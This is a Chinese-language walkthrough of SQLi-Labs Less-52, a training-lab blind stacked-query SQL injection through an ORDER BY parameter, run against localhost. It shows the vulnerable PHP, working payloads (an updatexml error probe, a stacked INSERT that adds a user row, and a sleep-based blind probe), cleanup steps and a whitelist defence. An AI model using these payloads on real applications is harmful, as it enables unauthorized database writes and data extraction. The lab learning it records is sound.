# SQLi-Labs Less-52 ORDER BY 堆叠注入（盲） 通关笔记

> L52 = L50 去掉报错输出。
>
> **不能"读"了，但还能"写"。**

---

## 一、这题在干什么

| 项目 | 内容 |
| --- | --- |
| 靶场 | SQLI-Labs |
| 关卡 | Less-52 (ORDER BY - Stacked Query - Blind) |
| 地址 | `http://localhost/sqli-labs/Less-52/?sort=1` |
| 类型 | 数字型 + ORDER BY |
| 报错输出 | ❌ 没有 |
| 能力 | **堆叠（只能写）** |

---

## 二、后台代码

```php
$sql = "SELECT * FROM users ORDER BY $id";

if (mysqli_multi_query($con1, $sql)) {
    // 无输出
}
```

---

## 三、我的解题步骤

### 步骤 1：确认没报错

```
?sort=1 and updatexml(1,concat(0x7e,database()),1)
```

**页面：空白（没有 XPATH 报错）。**

**报错注入用不了。**

### 步骤 2：堆叠写入

```
?sort=1; insert into users(id,username,password) values(89,0x733532,0x733532) -- 
```

> `0x733532` = `s52`

**数据库确认：**

```
id=89, username=s52
```

**实测成功。**

### 步骤 3：清理

```sql
delete from security.users where id=89;
```

---

## 四、原理分析

### 4.1 能做什么、不能做什么

| 手法 | 能读 | 能写 | 本关可用 |
| --- | --- | --- | --- |
| 报错注入 | ✅ | ❌ | ❌（无报错） |
| 时间盲注 | ✅ | ❌ | ✅ |
| **堆叠** | ✅ | ✅ | ✅ |

**这一关是"能写不能读（快速读）"的典型。**

**要读的话可以用时间盲注：**

```
?sort=1 and if(length(database())=8,sleep(1),0)
```

### 4.2 为什么"写"不受"无回显"影响

**`INSERT` 本来就不需要回显——它的效果在数据库里。**

**所以"盲"只影响"读"，不影响"写"。**

---

## 五、踩坑

### 坑 1：等报错

**没有报错。**

### 坑 2：以为盲就什么都做不了

**写操作照样生效。**

### 坑 3：不验证

**必须去数据库看。**

---

## 六、防御

```php
$allow = ['1','2','3'];
if (!in_array($sort, $allow, true)) $sort = '1';
```

---

## 七、总结

| 要点 | 内容 |
| --- | --- |
| 报错 | 无 |
| 能写 | ✅ |
| 能读 | 只能时间盲注 |
| payload | `?sort=1; insert ... -- ` |

**一句话**：

> **没有回显，只挡住"读"，挡不住"写"。**

---

## 参考

- [sqli-labs GitHub](https://github.com/Audi-1/sqli-labs)
